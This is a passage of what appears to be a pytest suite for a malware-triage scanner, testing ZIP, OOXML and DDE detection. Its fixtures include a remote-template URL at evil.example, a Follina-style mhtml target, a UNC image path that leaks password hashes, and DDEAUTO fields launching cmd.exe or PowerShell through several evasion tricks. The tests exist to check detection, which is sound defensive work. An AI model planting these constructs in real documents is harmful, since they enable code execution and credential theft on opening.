        for index in range(65536):
            archive.writestr(str(index), b"")
    # The attack the ZIP64 branch exists for. 65,536 entries overflow only
    # the 16-bit count; the directory still fits the 32-bit size field, so
    # the plain file above reads the same with or without ZIP64 handling and
    # proved nothing about it. Here the 32-bit field claims 100 bytes while
    # the ZIP64 record holds the real size. `zipfile` believes the ZIP64
    # record, so a check that did not would approve 100 and let it parse
    # the rest.
    understated = tmp_path / "understated.zip"
    raw = bytearray(zip64.read_bytes())
    end = raw.rfind(b"PK\x05\x06")
    raw[end + 12:end + 16] = (100).to_bytes(4, "little")
    understated.write_bytes(bytes(raw))
    return [plain, commented, zip64, understated]


def test_the_directory_size_agrees_with_zipfiles_own_reader(tmp_path):
    """The check guards nothing unless it reads the same end record `zipfile`
    is about to use. Held against `zipfile`'s private reader on an ordinary
    archive, one whose comment contains a decoy end-record signature, and one
    large enough to need ZIP64. The fallback parser is held to the same
    answers, for the Python that removes the private function."""
    for path in _zip_variants(tmp_path):
        with path.open("rb") as handle:  # binary API
            expected = zipfile._EndRecData(handle)[zipfile._ECD_SIZE]
        with path.open("rb") as handle:  # binary API
            fallback = archives_module._central_directory_bytes_fallback(handle)
        assert archives_module.central_directory_bytes(path) == expected, path.name
        assert fallback == expected, path.name


def test_a_file_with_no_end_record_has_no_directory_size(tmp_path):
    path = tmp_path / "not.zip"
    path.write_bytes(b"PK\x03\x04" + os.urandom(2000))
    assert archives_module.central_directory_bytes(path) is None


def test_an_archive_member_is_a_subject_in_the_envelope_stream(write):
    """The envelope defect: a ZIP carrying a disguised PE produced one
    envelope reading `info` with no findings, which the format defines as
    "examined, nothing found", while the scan failed on that very file."""
    report = analyse(write("bundle.zip", _zip_bytes([("invoice.pdf", _PE_BYTES)])))
    container, member = envelope_module.envelopes_for(report)

    assert container["severity"] == "high"
    assert container["findings"] == []
    assert container["contains"] == [member["subject"]["id"]]
    assert member["subject"]["contained_in"] == container["subject"]["id"]
    assert "extension_mismatch" in {f["key"] for f in member["findings"]}


def test_every_envelope_agrees_with_the_report_it_came_from(write):
    """`Report.severity`'s docstring has said since v0.5.5 that the corpus
    harness, the envelope and the exit code all ask it what a file is worth.
    The envelope never did. Now every envelope in the tree, at every depth,
    carries the severity of the report it was made from."""
    inner = _zip_bytes([("invoice.pdf", _PE_BYTES), ("notes.txt", _LETTER)])
    outer = _zip_bytes([("inner.zip", inner), ("readme.txt", _LETTER)])
    report = analyse(write("outer.zip", outer))

    def walk(node):
        yield node
        for child in node.children:
            yield from walk(child)

    nodes = list(walk(report))
    envelopes = list(envelope_module.envelopes_for(report))
    assert len(envelopes) == len(nodes) == 5
    assert [e["severity"] for e in envelopes] == [n.severity for n in nodes]
    assert envelopes[0]["severity"] == "high"


def test_a_nested_member_points_at_its_own_container(write):
    inner = _zip_bytes([("invoice.pdf", _PE_BYTES)])
    report = analyse(write("outer.zip", _zip_bytes([("inner.zip", inner)])))
    outer_env, inner_env, pe_env = envelope_module.envelopes_for(report)

    assert inner_env["subject"]["contained_in"] == outer_env["subject"]["id"]
    assert pe_env["subject"]["contained_in"] == inner_env["subject"]["id"]
    assert "contained_in" not in outer_env["subject"]


def test_a_members_name_never_reaches_an_envelope(write):
    """The rule that predates members: no path and no filename. A member's
    name inside an archive is a filename the sample chose, so members are
    linked by content hash and by nothing else."""
    body = _zip_bytes([("Q3-payroll-hendricks.pdf", _PE_BYTES)])
    report = analyse(write("outer.zip", body))
    rendered = json.dumps(envelope_module.to_envelopes([report]))
    assert "hendricks" not in rendered
    assert "outer.zip" not in rendered


def test_the_list_form_includes_members_too(write):
    """`to_envelopes` was the other way in, and it called `to_envelope` on
    the top-level reports only, so it had the same defect."""
    report = analyse(write("bundle.zip", _zip_bytes([("invoice.pdf", _PE_BYTES)])))
    assert len(envelope_module.to_envelopes([report])) == 2


def test_the_cli_writes_an_envelope_for_every_member(write, tmp_path):
    write("bundle.zip", _zip_bytes([("invoice.pdf", _PE_BYTES), ("a.txt", _LETTER)]))
    out = tmp_path / "env.jsonl"
    code = cli.main(["scan", str(tmp_path / "bundle.zip"), "--envelope", str(out), "-q"])
    lines = [json.loads(line) for line in out.read_text(encoding="utf-8").splitlines()]

    assert code == cli.EXIT_FINDINGS
    assert len(lines) == 3
    assert lines[0]["severity"] == "high"
    assert all(line["envelope_version"] == "1.0" for line in lines)
    assert all(line["subject"].get("contained_in") == lines[0]["subject"]["id"]
               for line in lines[1:])


def test_a_directory_exactly_at_the_limit_is_opened_and_one_byte_over_is_not(write):
    """The limit is the largest directory opened, so a directory of exactly
    that size is opened. Pinned because an off-by-one here is invisible
    everywhere else."""
    path = write("five.zip", _zip_bytes([(f"f{i}.txt", b"x" * 40) for i in range(5)]))
    size = archives_module.central_directory_bytes(path)

    at_limit = analyse(path, config={**DEFAULT_CONFIG, "archive_max_directory_bytes": size})
    under = analyse(path, config={**DEFAULT_CONFIG, "archive_max_directory_bytes": size - 1})

    assert len(at_limit.children) == 5
    assert under.children == [] and _archive_data(under)["truncated"] is True


# The fourth instance, found by looking for it
#
# After v0.5.14 the lesson recorded was: the next time two computations of one
# question are found, search for every caller before fixing one. The search
# found the human report and the envelope answering "was this fully examined?"
# differently, a member removed by an antivirus vanishing without a record,
# and the envelope publishing a member's filename and a staging path.

def _refused_zip(write):
    body = _zip_bytes([("invoice.pdf", _PE_BYTES)] + [(f"pad{i}", b"x") for i in range(200)])
    return analyse(write("refused.zip", body),
                   config={**DEFAULT_CONFIG, "archive_max_directory_bytes": 1024})


def test_an_archive_refused_unopened_does_not_read_as_examined(write):
    """`info`, no findings, nothing incomplete is "examined, nothing found".
    For a ZIP the tool refused to open, that was a false statement, and the
    human report beside it said the opposite."""
    envelope = envelope_module.to_envelope(_refused_zip(write))

    assert envelope["findings"] == []
    reasons = " ".join(entry["reason"] for entry in envelope["incomplete"])
    assert "not opened" in reasons


def test_the_envelope_and_the_human_report_list_the_same_gaps(write):
    """One computation, `Report.thin()`, behind both. They disagreed because
    the renderer built its own list and the envelope read `errors` alone."""
    report = _refused_zip(write)
    report.errors["pe"] = "ValueError: something that did not run"
    envelope = envelope_module.to_envelope(report)

    assert len(envelope["incomplete"]) == len(report.errors) + len(report.thin())
    rendered = cli.render_human(report)
    for source in list(report.errors) + list(report.thin()):
        assert source in rendered


def test_a_member_removed_before_analysis_is_recorded(write, monkeypatch):
    """The silent `continue`. On Windows an antivirus quarantines what was
    just written to the temp directory, which removes exactly the members it
    recognised, and the archive used to read as clean and empty."""
    real_copy = archives_module._copy_bounded

    def copy_then_quarantine(source, target, budget, chunk=262144):
        result = real_copy(source, target, budget, chunk)
        target.unlink()
        return result

    monkeypatch.setattr(archives_module, "_copy_bounded", copy_then_quarantine)
    report = analyse(write("bundle.zip", _zip_bytes([("invoice.pdf", _PE_BYTES)])))

    assert report.children == []
    assert "gone before it could be analysed" in report.errors["archive.member 1"]
    envelope = envelope_module.to_envelope(report)
    assert any(entry["source"] == "archive.member 1" for entry in envelope["incomplete"])


def test_an_unreadable_member_leaves_neither_its_name_nor_a_path(write, monkeypatch):
    """The record of a failed member used to be keyed `archive.<its name>`
    with the exception's own text as the reason, and that text quotes the
    staging path. Both went into the envelope."""
    real_analyse = pipeline_module.analyse

    def unreadable_members(path, *args, **kwargs):
        if kwargs.get("_depth", 0) > 0:
            raise PermissionError(13, "Permission denied", str(path))
        return real_analyse(path, *args, **kwargs)

    monkeypatch.setattr(pipeline_module, "analyse", unreadable_members)
    report = real_analyse(write("bundle.zip",
                                _zip_bytes([("Q3-payroll-hendricks.pdf", _PE_BYTES)])))
    rendered = json.dumps(envelope_module.to_envelope(report))

    assert "hendricks" not in rendered
    assert "maltriage-" not in rendered and tempfile.gettempdir() not in rendered
    assert report.errors["archive.member 1"] == "PermissionError: Permission denied"


def _scrubbed(text, filename="sample.bin", path="/nowhere/sample.bin"):
    report = Report(path=path, filename=filename, size_bytes=1)
    return envelope_module._scrub(text, report)


@pytest.mark.parametrize("message,gone", [
    ("PermissionError: [Errno 13] Permission denied: "
     "'C:\\\\Users\\\\jhlab\\\\Documents\\\\Q3 payroll.xlsx'", ["jhlab", "Q3", "payroll"]),
    ('yara: could not open file "C:\\\\Cybersecutiy APPS\\\\rules\\\\x.yar"',
     ["Cybersecutiy", "APPS", "rules"]),
    ("config: 'C:\\\\Cybersecutiy APPS\\\\MAL-TRIAGE\\\\rules' is not a rule file or directory",
     ["Cybersecutiy", "MAL-TRIAGE"]),
    ("could not read C:\\\\Users\\\\jhlab\\\\AppData\\\\Local\\\\Temp\\\\maltriage-x\\\\a",
     ["jhlab", "AppData", "maltriage-x"]),
    ("share \\\\\\\\fileserver\\\\malware\\\\rules is offline", ["fileserver", "malware"]),
    ("config: /home/john/rules/extra.yar could not be resolved", ["john", "extra.yar"]),
])
def test_the_scanning_machine_is_scrubbed_out_of_a_reason(message, gone):
    """Windows messages, because that is where this tool is run and this
    container never produces one. Python quotes the file in every `OSError`,
    and this project's own rule-directory messages now quote theirs too: a
    bare path is cut short at its first space by anything trying to remove
    it, and `C:\\Cybersecutiy APPS` has one."""
    scrubbed = _scrubbed(message)
    for fragment in gone:
        assert fragment not in scrubbed, (fragment, scrubbed)
    assert "<path>" in scrubbed


@pytest.mark.parametrize("message", [
    "zip: central directory of 11147 bytes is larger than archive_max_directory_bytes",
    "pdf_with_automatic_action matched /JS beside /AA",
    "strings: only the first 2048 of 9000 strings were kept",
])
def test_a_reason_with_no_path_in_it_is_left_alone(message):
    """`/JS` and `/AA` are one-component names, and a scrub that ate them
    would make the reasons it protects useless."""
    assert _scrubbed(message) == message


def test_the_subjects_own_name_is_scrubbed_and_a_short_one_is_not_overreached():
    assert "hendricks" not in _scrubbed(
        "could not parse Q3-payroll-hendricks.xlsx at all", filename="Q3-payroll-hendricks.xlsx")
    # A two-letter name would match inside half the words in a sentence.
    assert _scrubbed("a failure in an area", filename="an") == "a failure in an area"


def test_the_machines_own_directories_are_removed_even_with_spaces(monkeypatch):
    """The exact-string pass, which is what catches a home or temp directory
    whose name has a space in it and was written unquoted."""
    monkeypatch.setattr(envelope_module.tempfile, "gettempdir",
                        lambda: "C:\\Users\\Jane Whitlock\\AppData\\Local\\Temp")
    text = _scrubbed("staging under C:\\Users\\Jane Whitlock\\AppData\\Local\\Temp was full")
    assert "Whitlock" not in text


@needs_yara
def test_a_missing_rule_directory_is_reported_locally_and_scrubbed_remotely(write, tmp_path):
    """The local report names the directory, which is what its reader needs.
    The envelope must not, and the directory name has a space in it."""
    missing = tmp_path / "Cybersecutiy APPS" / "rules"
    report = analyse(write("a.bin", b"hello" * 40),
                     config={**DEFAULT_CONFIG, "yara_rule_paths": [str(missing)]})

    assert "Cybersecutiy APPS" in cli.render_human(report)
    remote = json.dumps(envelope_module.to_envelope(report))
    # Both halves. Unquoted, a path is cut at its first space by anything
    # trying to remove it, so the half after the space is what would leak;
    # checking only the first half passed with the quoting fix reverted.
    assert "Cybersecutiy" not in remote and "APPS" not in remote


def test_no_long_dashes_anywhere_in_the_repository():
    """The owner asked for none, in any of the content. Three cleanups each
    removed what they searched for, and each searched for ` -- ` with a space
    on both sides, so a long dash ending a line had no trailing space and
    survived every one of them: eighteen did. This checks all four
    spellings, so the next one fails here rather than in a fifth cleanup.

    One exemption: the changelog names the sequence it removed, in
    backticks, which is a reference to the thing rather than a use of it."""
    root = Path(__file__).resolve().parent.parent
    # Assembled from parts, so this line does not contain what it searches
    # for and is not its own first offender.
    pair = "-" * 2
    pattern = re.compile(f" {pair}$| {pair} |{chr(0x2014)}|{chr(0x2013)}", re.MULTILINE)
    offenders = []
    for path in sorted(root.rglob("*")):
        if path.suffix not in {".py", ".md", ".yar", ".toml", ".txt"} or not path.is_file():
            continue
        if any(part.startswith(".") or part in {"build", "dist"} or part.endswith(".egg-info")
               for part in path.relative_to(root).parts):
            continue
        text = path.read_text(encoding="utf-8").replace(f"` {pair} `", "")
        for match in pattern.finditer(text):
            line = text.count("\n", 0, match.start()) + 1
            offenders.append(f"{path.relative_to(root)}:{line}")
    assert not offenders, offenders


# External relationships in OOXML, the first v0.6 detection
#
# A document with no macros can still make Office fetch something on open,
# and that is how remote template injection and the Follina chain worked.
# Every hyperlink is also an external relationship, so the rule is about what
# loads by itself.

_REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"


def _rels(*relations):
    body = "".join(
        f'<Relationship Id="r{index}" Type="{_REL}{kind}" Target="{target}"'
        + (' TargetMode="External"' if external else "") + "/>"
        for index, (kind, target, external) in enumerate(relations))
    return f"<Relationships>{body}</Relationships>".encode()


def _docx_with(write, rels, part="word/_rels/settings.xml.rels", name="report.docx"):
    return analyse(write(name, _zip_bytes(_OOXML_PARTS + [(part, rels)])))


def _ooxml_findings(report):
    return {f["key"]: f for f in report.findings if f["key"].startswith("ooxml_")}


def test_a_remote_template_is_reported(write):
    report = _docx_with(write, _rels(("attachedTemplate", "https://evil.example/t.dotm", True)))
    finding = _ooxml_findings(report)["ooxml_remote_template"]

    assert finding["severity"] == "low"
    assert finding["discriminator"] == "attachedTemplate"
    assert "https://evil.example/t.dotm" in finding["detail"]


def test_a_follina_shaped_external_object_is_reported(write):
    """`oleObject` with an `mhtml:` target in `document.xml.rels` is how the
    Follina chain reached its payload with no macro anywhere in the file."""
    report = _docx_with(write, _rels(
        ("oleObject", "mhtml:https://evil.example/x!x-usc:https://evil.example/y", True)),
        part="word/_rels/document.xml.rels")
    finding = _ooxml_findings(report)["ooxml_external_reference"]

    assert finding["discriminator"] == "oleObject"
    assert finding["severity"] == "low"
    assert {e["name"]: e["value"] for e in finding["evidence"]}["scheme"] == "mhtml"


def test_a_hyperlink_is_counted_and_not_reported(write):
    """Every document with a link in it has one of these. A rule that
    reported them would fire on most of a document corpus and say nothing."""
    report = _docx_with(write, _rels(("hyperlink", "https://example.com", True),
                                     ("hyperlink", "https://example.org", True)),
                        part="word/_rels/document.xml.rels")

    assert _archive_data(report)["relationships"]["hyperlinks"] == 2
    assert _ooxml_findings(report) == {}


def test_an_internal_relationship_is_not_external(write):
    report = _docx_with(write, _rels(("attachedTemplate", "file:///C:/Templates/Normal.dotm", False)))
    assert _ooxml_findings(report) == {}


@pytest.mark.parametrize("rels", [
    # A character reference: `External` to Word, not to a naive pattern.
    f"<Relationships><Relationship Id='r1' Type='{_REL}attachedTemplate' "
    f"Target='https://e/t' TargetMode='Ext&#101;rnal'/></Relationships>".encode(),
    # A hexadecimal one, in the type as well.
    f'<Relationships><Relationship Id="r1" Type="{_REL}attached&#x54;emplate" '
    f'Target="https://e/t" TargetMode="&#x45;xternal"/></Relationships>'.encode(),
    # A namespace prefix on the element.
    f'<r:Relationships xmlns:r="x"><r:Relationship Id="r1" Type="{_REL}attachedTemplate" '
    f'Target="https://e/t" TargetMode="External"/></r:Relationships>'.encode(),
    # UTF-16, where a pattern written for UTF-8 sees only alternate NULs.
    ("\ufeff" + f'<Relationships><Relationship Id="r1" Type="{_REL}attachedTemplate" '
     f'Target="https://e/t" TargetMode="External"/></Relationships>').encode("utf-16-le"),
    # Attributes split across lines, in an unusual order.
    f'<Relationships><Relationship\n  TargetMode="External"\n  Target="https://e/t"\n'
    f'  Type="{_REL}attachedTemplate" Id="r1" /></Relationships>'.encode(),
])
def test_the_ways_past_a_pattern_match_are_closed(write, rels):
    """Word decodes XML before acting on it, so anything a pattern does not
    decode is a way past it. Each of these was one."""
    report = _docx_with(write, rels)
    assert "ooxml_remote_template" in _ooxml_findings(report)


def test_a_unc_image_says_what_it_costs(write):
    """An external image is fetched to render, and a UNC target makes Windows
    authenticate to whoever serves it, so the password hash leaves with no
    click. The detail says so because the type alone does not."""
    report = _docx_with(write, _rels(("image", "\\\\attacker\\share\\x.png", True)),
                        part="word/_rels/document.xml.rels")
    finding = _ooxml_findings(report)["ooxml_external_reference"]

    assert finding["discriminator"] == "image"
    # `low`, not `info`: an image loads to be rendered, with no click, and
    # that is what separates it from a hyperlink.
    assert finding["severity"] == "low"
    assert "password hash" in finding["detail"]
    assert {e["name"]: e["value"] for e in finding["evidence"]}["scheme"] == "unc"


def test_an_external_relationship_that_does_not_load_itself_is_info(write):
    report = _docx_with(write, _rels(("video", "https://example.com/v.mp4", True)),
                        part="word/_rels/document.xml.rels")
    assert _ooxml_findings(report)["ooxml_external_reference"]["severity"] == "info"


def test_fifty_linked_images_are_one_finding(write):
    """One per relationship type, with a count, so a catalogue of linked
    images is one line rather than fifty."""
    report = _docx_with(write, _rels(*[("image", f"https://cdn.example/{n}.png", True)
                                       for n in range(50)]),
                        part="word/_rels/document.xml.rels")
    findings = [f for f in report.findings if f["key"] == "ooxml_external_reference"]

    assert len(findings) == 1
    assert {e["name"]: e["value"] for e in findings[0]["evidence"]}["count"] == 50
    assert "and 49 more" in findings[0]["detail"]


def test_relationships_are_read_only_in_a_document(write):
    """A `.rels` file inside a plain ZIP is somebody's file, not a part map."""
    body = _zip_bytes([("notes/_rels/a.rels",
                        _rels(("attachedTemplate", "https://e/t", True)))])
    report = analyse(write("bundle.zip", body))
    assert "relationships" not in _archive_data(report)
    assert _ooxml_findings(report) == {}


def test_a_truncated_listing_cannot_prove_there_is_no_remote_template(write):
    # Pictures would be opened last, and the template found (v0.7.35).
    parts = _OOXML_PARTS + [(f"word/_rels/part{n}.xml.rels", _rels()) for n in range(40)]
    parts.append(("word/_rels/settings.xml.rels",
                  _rels(("attachedTemplate", "https://e/t", True))))
    report = analyse(write("report.docx", _zip_bytes(parts)),
                     config={**DEFAULT_CONFIG, "archive_max_entries": 5})
    archive = _archive_data(report)

    assert archive["truncated"] is True
    assert any("no external relationship is not evidence" in note
               for note in archive["parse_errors"])


def test_a_flood_of_external_relationships_is_capped_and_says_so(write):
    report = _docx_with(write, _rels(*[("image", f"https://cdn.example/{n}.png", True)
                                       for n in range(300)]),
                        part="word/_rels/document.xml.rels")
    archive = _archive_data(report)

    assert len(archive["relationships"]["external"]) == 256
    assert archive["relationships"]["truncated"] is True
    assert any("list is partial" in note for note in archive["parse_errors"])


def test_a_target_cannot_put_a_terminal_escape_in_a_report(write):
    """The target is text the sample wrote, and it reaches a terminal."""
    report = _docx_with(write, _rels(("attachedTemplate", "https://e/\x1b[2Jt", True)))
    assert "\x1b" not in _ooxml_findings(report)["ooxml_remote_template"]["detail"]


def test_no_relationship_finding_reaches_the_gate(write):
    """`low` at most, for the reason the macro keys are: a corporate template
    on SharePoint and an image on a file share are ordinary, and a document
    corpus has to price that before anything here can fail a build."""
    report = _docx_with(write, _rels(("attachedTemplate", "https://e/t", True),
                                     ("oleObject", "mhtml:https://e/x", True),
                                     ("image", "\\\\h\\s\\x.png", True)))
    assert {f["severity"] for f in _ooxml_findings(report).values()} <= {"info", "low"}


# DDE fields, the last piece of the external relationships item
#
# A DDE field asks Office to start an application and talk to it. In 2017 it
# ran `cmd.exe` from documents with no macro in them. Word builds a field's
# instruction from every `instrText` between its marks, so the fixtures here
# split, nest, escape and rename the way an author would to get past a
# reader that looked at one string.

_W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'


def _complex(*pieces, result="", prefix="w"):
    p = prefix
    runs = [f'<{p}:r><{p}:fldChar {p}:fldCharType="begin"/></{p}:r>']
    for piece in pieces:
        runs.append(piece if piece.startswith("<") else
                    f'<{p}:r><{p}:instrText xml:space="preserve">{piece}</{p}:instrText></{p}:r>')
    runs.append(f'<{p}:r><{p}:fldChar {p}:fldCharType="separate"/></{p}:r>')
    runs.append(f'<{p}:r><{p}:t>{result}</{p}:t></{p}:r>')
    runs.append(f'<{p}:r><{p}:fldChar {p}:fldCharType="end"/></{p}:r>')
    return "".join(runs)


def _document(body, prefix="w"):
    namespace = _W.replace("xmlns:w=", f"xmlns:{prefix}=")
    return (f'<?xml version="1.0"?><{prefix}:document {namespace}><{prefix}:body>'
            f'<{prefix}:p>{body}</{prefix}:p></{prefix}:body></{prefix}:document>').encode()


def _docx_document(write, xml, part="word/document.xml", name="letter.docx"):
    parts = [(n, b) for n, b in _OOXML_PARTS if n != part] + [(part, xml)]
    return analyse(write(name, _zip_bytes(parts)))


_CMD = r'DDEAUTO "c:\\windows\\system32\\cmd.exe" "/k calc.exe"'


def test_a_dde_field_that_starts_a_command_interpreter_is_reported(write):
    report = _docx_document(write, _document(_complex(_CMD)))
    finding = _ooxml_findings(report)["ooxml_dde_command"]

    assert finding["severity"] == "medium"
    assert finding["discriminator"] == "DDEAUTO"
    assert "cmd" in finding["detail"]
    # The command it would run is the payload, and stays out of the report.
    assert "calc" not in finding["detail"]
    assert at_gate(report, "medium")


def test_a_dde_field_split_across_runs_is_one_field(write):
    """The first thing an author tries: Word joins the pieces, so must this."""
    report = _docx_document(write, _document(_complex(
        "DD", "EAU", r'TO "c:\\Windows\\System32\\cmd.exe" "/c x"')))
    assert "ooxml_dde_command" in _ooxml_findings(report)


def test_a_dde_field_named_by_a_quote_field_is_found(write):
    """`{ QUOTE 68 68 69 65 85 84 79 }` is `DDEAUTO`, and the name never
    appears in the instruction text at all."""
    codes = " ".join(str(ord(c)) for c in "DDEAUTO")
    inner = _complex(f"QUOTE {codes}")
    report = _docx_document(write, _document(_complex(
        inner, r' "C:\\Programs\\Microsoft\\Office\\MSWord.exe\\..\\..\\..\\..\\windows'
               r'\\system32\\WindowsPowerShell\\v1.0\\powershell.exe" "-c x"')))
    finding = _ooxml_findings(report)["ooxml_dde_command"]
    assert "powershell" in finding["detail"]


def test_a_nested_field_contributes_its_cached_result(write):
    inner = _complex('IF 1 = 1 "DDEAUTO" "PAGE"', result="DDEAUTO")
    report = _docx_document(write, _document(_complex(inner, ' cmd "/c x"')))
    assert "ooxml_dde_command" in _ooxml_findings(report)


def test_a_dde_field_survives_character_references_and_case(write):
    report = _docx_document(write, _document(_complex(
        'dd&#101;auto &quot;c:\\\\windows\\\\system32\\\\cmd.exe&quot; &quot;/c x&quot;')))
    assert _ooxml_findings(report)["ooxml_dde_command"]["discriminator"] == "DDEAUTO"


def test_a_dde_field_under_another_prefix_is_found(write):
    """`w:` is a convention. The namespace is what Word reads."""
    report = _docx_document(write, _document(_complex(_CMD, prefix="q"), prefix="q"))
    assert "ooxml_dde_command" in _ooxml_findings(report)


def test_a_simple_dde_field_linking_a_workbook_is_low(write):
    """DDE that names Excel is a document linking to a range: unusual, old,
    and ordinary. It is reported and kept away from the gate."""
    body = '<w:fldSimple w:instr=" DDE Excel &quot;C:\\\\q\\\\sales.xlsx&quot; R1C1 \\a"><w:r><w:t>4</w:t></w:r></w:fldSimple>'
    report = _docx_document(write, _document(body))
    findings = _ooxml_findings(report)

    assert findings["ooxml_dde"]["severity"] == "low"
    assert findings["ooxml_dde"]["discriminator"] == "DDE"
    assert "Excel" in findings["ooxml_dde"]["detail"]
    assert "ooxml_dde_command" not in findings
    assert not at_gate(report, "medium")


def test_ordinary_fields_are_not_dde(write):
    body = (_complex("PAGE", result="3") + _complex('HYPERLINK "https://e.example/"')
            + _complex('TOC \\o "1-3"') + '<w:r><w:t>DDEAUTO cmd /c in plain text</w:t></w:r>'
            + '<w:r><w:tab/><w:instrText/></w:r>')
    report = _docx_document(write, _document(body))
    assert not {"ooxml_dde", "ooxml_dde_command"} & set(_ooxml_findings(report))


def test_text_in_a_field_result_is_not_its_instruction(write):
    """The cached result is what the reader sees on the page. A field whose
    result reads DDEAUTO is a field showing that word, not running it."""
    report = _docx_document(write, _document(_complex("PAGE", result="DDEAUTO cmd")))
    assert not {"ooxml_dde", "ooxml_dde_command"} & set(_ooxml_findings(report))


def test_dde_is_found_in_a_main_document_with_another_name(write):
    """OPC finds the main document through a relationship, so its name is the
    author's choice. A rule that read `word/document.xml` only would be a
    rule about filenames."""
    report = _docx_document(write, _document(_complex(_CMD)), part="x/main.xml")
    assert "ooxml_dde_command" in _ooxml_findings(report)


def test_dde_is_found_in_a_utf16_part(write):
    xml = _document(_complex(_CMD)).decode().replace('version="1.0"?',
                                                      'version="1.0" encoding="UTF-16"?')
    report = _docx_document(write, b"\xff\xfe" + xml.encode("utf-16-le"))
    assert "ooxml_dde_command" in _ooxml_findings(report)


def test_an_excel_dde_link_to_a_command_interpreter_is_reported(write):
    link = (b'<?xml version="1.0"?><externalLink xmlns="http://schemas.openxmlformats.org/'
            b'spreadsheetml/2006/main"><ddeLink ddeService="cmd" ddeTopic="/c calc">'
            b'<ddeItems><ddeItem name="A0"/></ddeItems></ddeLink></externalLink>')
    parts = [("[Content_Types].xml", b"<Types/>" + b" " * 100),
             ("xl/workbook.xml", b"<workbook/>" + b" " * 200),
             ("xl/externalLinks/externalLink1.xml", link)]
    report = analyse(write("book.xlsx", _zip_bytes(parts)))
    finding = _ooxml_findings(report)["ooxml_dde_command"]

    assert finding["discriminator"] == "ddeLink"
    assert "calc" not in finding["detail"]


def test_a_dde_server_cannot_put_a_terminal_escape_in_a_report(write):
    body = '<w:fldSimple w:instr="DDE Ex\x1b[2Jcel x y"/>'
    report = _docx_document(write, _document(body))
    assert "\x1b" not in _ooxml_findings(report)["ooxml_dde"]["detail"]


def test_dde_is_read_only_in_a_document(write):
    """A ZIP that is not OOXML has no fields, whatever a member says."""
    report = analyse(write("backup.zip", _zip_bytes([("notes.xml", _document(_complex(_CMD)))])))
    assert not {"ooxml_dde", "ooxml_dde_command"} & set(_ooxml_findings(report))


def test_a_part_larger_than_is_read_says_so(write, monkeypatch):
    monkeypatch.setattr(archives_module, "_FIELD_READ_LIMIT", 64)
    report = _docx_document(write, _document(_complex(_CMD)))
    assert any("larger than was read" in note
               for note in _archive_data(report)["parse_errors"])


def test_a_truncated_listing_cannot_prove_there_is_no_dde_field(write):
    parts = _OOXML_PARTS + [(f"word/media/image{n}.png", b"\x89PNG\r\n\x1a\n" + bytes(64))
                            for n in range(40)]
    report = analyse(write("report.docx", _zip_bytes(parts)),
                     config={**DEFAULT_CONFIG, "archive_max_entries": 5})
    assert any("no DDE field is not evidence" in note
               for note in _archive_data(report)["parse_errors"])


def test_dde_fields_are_counted_once_per_kind(write):
    report = _docx_document(write, _document(_complex(_CMD) * 3))
    findings = [f for f in report.findings if f["key"] == "ooxml_dde_command"]

    assert len(findings) == 1
    assert "3 in all" in findings[0]["detail"]


def test_an_empty_instruction_piece_does_not_swallow_the_next(write):
    """`<w:instrText/>` is empty. Read as an opening tag, it would run on to
    the next piece's closing tag and turn that piece into markup."""
    report = _docx_document(write, _document(_complex(
        '<w:r><w:instrText/></w:r>', _CMD)))
    assert "ooxml_dde_command" in _ooxml_findings(report)


def test_a_field_in_another_fields_result_is_not_its_instruction(write):
    """Only what sits before the dividing mark is the instruction. A field
    nested in the result is part of what the page shows."""
    codes = " ".join(str(ord(c)) for c in "DDEAUTO")
    body = ('<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
            '<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
            + _complex(f"QUOTE {codes}") +
            '<w:r><w:fldChar w:fldCharType="end"/></w:r>')
    report = _docx_document(write, _document(body))
    assert not {"ooxml_dde", "ooxml_dde_command"} & set(_ooxml_findings(report))


def test_only_result_text_is_a_nested_fields_value(write):
    """Text before a nested field's dividing mark is not its cached result."""
    inner = _complex("<w:r><w:t>DDEAUTO</w:t></w:r>", 'IF 1 = 1 "x" "y"')
    report = _docx_document(write, _document(_complex(inner, ' cmd "/c x"')))
    assert not {"ooxml_dde", "ooxml_dde_command"} & set(_ooxml_findings(report))


def test_an_empty_result_run_does_not_swallow_the_next(write):
    inner = ('<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
             '<w:r><w:instrText>IF 1 = 1 "DDEAUTO" "x"</w:instrText></w:r>'
             '<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
             '<w:r><w:t/></w:r><w:r><w:t>DDEAUTO</w:t></w:r>'
             '<w:r><w:fldChar w:fldCharType="end"/></w:r>')
    report = _docx_document(write, _document(_complex(inner, ' cmd "/c x"')))
    assert "ooxml_dde_command" in _ooxml_findings(report)


# OLE2 compound files, the v0.6 container
#
# Fixtures are built here by a writer checked against olefile, then broken
# the ways a hostile file would break them: chains that loop or leave the
# file, sibling pointers that cycle, headers that claim a billion sectors.


def _cfb(tree, root_clsid=b"\x00" * 16):
    """A version 3 compound file holding `tree`, plus where things landed.

    `tree` maps a name to bytes (a stream) or to another mapping (a storage).
    Siblings are chained through their right pointers, a degenerate tree
    every reader accepts. Streams under 4096 bytes go in the mini stream, as
    Office puts them.
    """
    SS, END, FREE, FATS, NONE = 512, 0xFFFFFFFE, 0xFFFFFFFF, 0xFFFFFFFD, 0xFFFFFFFF
    entries = [{"name": "Root Entry", "type": 5, "left": NONE, "right": NONE,
                "child": NONE, "clsid": root_clsid, "start": END, "size": 0, "data": None}]

    def add(mapping, parent):
        previous = None
        for name, value in mapping.items():
            index = len(entries)
            entry = {"name": name, "type": 1 if isinstance(value, dict) else 2,
                     "left": NONE, "right": NONE, "child": NONE, "clsid": b"\x00" * 16,
                     "start": END, "size": 0, "data": None}
            entries.append(entry)
            if previous is None:
                entries[parent]["child"] = index
            else:
                entries[previous]["right"] = index
            previous = index
            if isinstance(value, dict):
                add(value, index)
            else:
                entry["data"] = value
                entry["size"] = len(value)
    add(tree, 0)

    mini = bytearray()
    minifat = []
    regular = []  # (entry index, data)
    for index, entry in enumerate(entries):
        if entry["data"] is None:
            continue
        data = entry["data"]
        if len(data) < 4096:
            if not data:
                entry["start"] = END
                continue
            first = len(mini) // 64
            count = -(-len(data) // 64)
            entry["start"] = first
            minifat.extend(list(range(first + 1, first + count)) + [END])
            mini += data + b"\x00" * (count * 64 - len(data))
        else:
            regular.append((index, data))

    dir_sectors = -(-len(entries) * 128 // SS)
    minifat_sectors = -(-len(minifat) * 4 // SS) if minifat else 0
    mini_sectors = -(-len(mini) // SS) if mini else 0
